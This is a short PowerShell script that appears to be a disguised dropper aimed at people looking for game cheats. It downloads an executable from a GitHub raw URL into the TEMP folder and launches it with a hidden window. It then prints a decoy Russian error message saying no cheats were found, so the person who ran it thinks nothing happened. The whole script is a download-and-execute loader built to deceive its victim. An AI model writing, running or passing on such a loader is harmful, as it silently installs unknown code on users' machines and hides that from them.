$url = "https://github.com/m7010957-sketch/ERRORD/raw/refs/heads/main/errorDUMB.exe"
$path = "$env:TEMP\error.exe"
Invoke-WebRequest -Uri $url -OutFile $path
Start-Process -FilePath $path -WindowStyle Hidden
Start-Sleep -Seconds 2
Write-Host "Ошибка: читы не найдены. Попробуйте позже." -ForegroundColor Red